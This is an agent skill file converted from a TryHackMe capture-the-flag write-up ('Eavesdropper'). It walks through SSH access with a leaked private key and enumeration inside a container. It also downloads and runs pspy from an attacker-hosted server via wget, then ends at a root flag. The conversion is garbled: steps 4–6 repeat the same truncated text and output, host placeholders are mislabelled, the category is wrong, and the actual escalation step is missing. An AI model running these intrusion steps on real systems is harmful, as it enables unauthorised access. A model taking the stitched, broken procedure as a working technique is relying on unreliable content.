---
id: challenge-eavesdropper-a62a69
name: Eavesdropper
description: Hello again, hacker. After uncovering a user Frank's SSH private key, you've broken into a target environment. Download the SSH private key attached.
category: crypto
triggers: [eavesdropper, rsa, tryhackme]
tools: [wget, python, file, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-0af8f1d76d2b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Eavesdropper

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-0af8f1d76d2b.json` (`TECH-B5E9FD70548F0839`)
**Source validation:** `imported`

## When to use

- Eavesdropper
- rsa
- TryHackMe

## Steps

### 1. Task 1 - Download Keys

Hello again, hacker. After uncovering a user Frank's SSH private key, you've broken into a target environment. Download the SSH private key attached.

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Eavesdropper)-[2023.02.06|08:17:03(HKT)]
└> file idrsa.id-rsa
idrsa.id-rsa: OpenSSH private key
```

### 2. Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 1 port is opened: Open Ports | Service 22 | OpenSSH 8.2p1 Ubuntu

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Eavesdropper)-[2023.02.06|08:18:02(HKT)] └> export RHOSTS={target_ip} ┌[siunam♥earth]-(~/ctf/thm/ctf/Eavesdropper)-[2023.02.06|08:18:12(HKT)] └> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 3072 d4d1b67084a1900d584d1568cd2ee6bb (RSA) | ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAB

### 3. Initial Foothold

In task 1 and 2 description, we know that there is a user called frank and downloaded he's private SSH key! Let's use that key to SSH into user frank: I'm user frank!

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Eavesdropper)-[2023.02.06|08:21:43(HKT)] └> chmod 600 idrsa.id-rsa ┌[siunam♥earth]-(~/ctf/thm/ctf/Eavesdropper)-[2023.02.06|08:21:47(HKT)] └> ssh -i idrsa.id-rsa frank@$RHOSTS [...] frank@workstation:~$ whoami;hostname;id;ip a frank workstation uid=1000(frank) gid=1000(frank) groups=1000(frank),27(sudo) 1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00 inet 127.0.0.1/8 scope host lo valid_lft 

### 4. frank to root

Let's do some basic enumerations! Capabilities: Found .dockerenv file in /: According to the above .dockerenv file and this machine's IP address, it's clear that we're inside a Docker container. Listening ports: {target_ip} is listening on port 36587? Group: As you can see, user frank is inside the sudo group. However, we don't know his password, so we couldn't execute any OS command as root. Hmm... Now I wonder why ping binary has a Capability called cap_net_raw. According to HackTricks, cap_net

```bash
frank@workstation:~$ getcap -r / 2>/dev/null
/usr/bin/ping = cap_net_raw+ep
```

**Expected:** frank@workstation:~$ ls -lah / [...] -rwxr-xr-x 1 root root 0 Mar 14 2022 .dockerenv ... frank@workstation:~$ id uid=1000(frank) gid=1000(frank) groups=1000(frank),27(sudo) ... frank@workstation:~$ wget http://{target_ip}:8000/pspy64 -O /tmp/pspy;chmod +x /tmp/pspy;/tmp/pspy [...] 2023/02/06 01:07:25 CMD: UID=0 PID=14808 | sudo cat /etc/shadow 2023/02/06 01:07:45 CMD: UID=0 PID=14809 | sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups 2023/02/06 01:07:45 CMD: UID=0 PID=14810 | sshd: [accep

### 5. frank to root (command 2)

Let's do some basic enumerations! Capabilities: Found .dockerenv file in /: According to the above .dockerenv file and this machine's IP address, it's clear that we're inside a Docker container. Listening ports: {target_ip} is listening on port 36587? Group: As you can see, user frank is inside the sudo group. However, we don't know his password, so we couldn't execute any OS command as root. Hmm... Now I wonder why ping binary has a Capability called cap_net_raw. According to HackTricks, cap_net

```bash
frank@workstation:~$ netstat -tunlp
(No info could be read for "-p": geteuid()=1000 but you should be root.)
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 {target_ip}:36587        0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp6       0      0 :::22                   :::*                    LISTEN      -
udp        0      0 {target_ip}:50025        0.0.0.0:*                           -
```

**Expected:** frank@workstation:~$ ls -lah / [...] -rwxr-xr-x 1 root root 0 Mar 14 2022 .dockerenv ... frank@workstation:~$ id uid=1000(frank) gid=1000(frank) groups=1000(frank),27(sudo) ... frank@workstation:~$ wget http://{target_ip}:8000/pspy64 -O /tmp/pspy;chmod +x /tmp/pspy;/tmp/pspy [...] 2023/02/06 01:07:25 CMD: UID=0 PID=14808 | sudo cat /etc/shadow 2023/02/06 01:07:45 CMD: UID=0 PID=14809 | sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups 2023/02/06 01:07:45 CMD: UID=0 PID=14810 | sshd: [accep

### 6. frank to root (command 3)

Let's do some basic enumerations! Capabilities: Found .dockerenv file in /: According to the above .dockerenv file and this machine's IP address, it's clear that we're inside a Docker container. Listening ports: {target_ip} is listening on port 36587? Group: As you can see, user frank is inside the sudo group. However, we don't know his password, so we couldn't execute any OS command as root. Hmm... Now I wonder why ping binary has a Capability called cap_net_raw. According to HackTricks, cap_net

```bash
┌[siunam♥earth]-(/opt/pspy)-[2023.02.06|09:05:52(HKT)]
└> python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

**Expected:** frank@workstation:~$ ls -lah / [...] -rwxr-xr-x 1 root root 0 Mar 14 2022 .dockerenv ... frank@workstation:~$ id uid=1000(frank) gid=1000(frank) groups=1000(frank),27(sudo) ... frank@workstation:~$ wget http://{target_ip}:8000/pspy64 -O /tmp/pspy;chmod +x /tmp/pspy;/tmp/pspy [...] 2023/02/06 01:07:25 CMD: UID=0 PID=14808 | sudo cat /etc/shadow 2023/02/06 01:07:45 CMD: UID=0 PID=14809 | sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups 2023/02/06 01:07:45 CMD: UID=0 PID=14810 | sshd: [accep

### 7. Rooted

flag.txt:

```bash
root@workstation:/home/frank# cat /root/flag.txt
<REDACTED_FLAG>
```

## Placeholders to review

`HKT`, `PID`, `LISTEN`, `REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
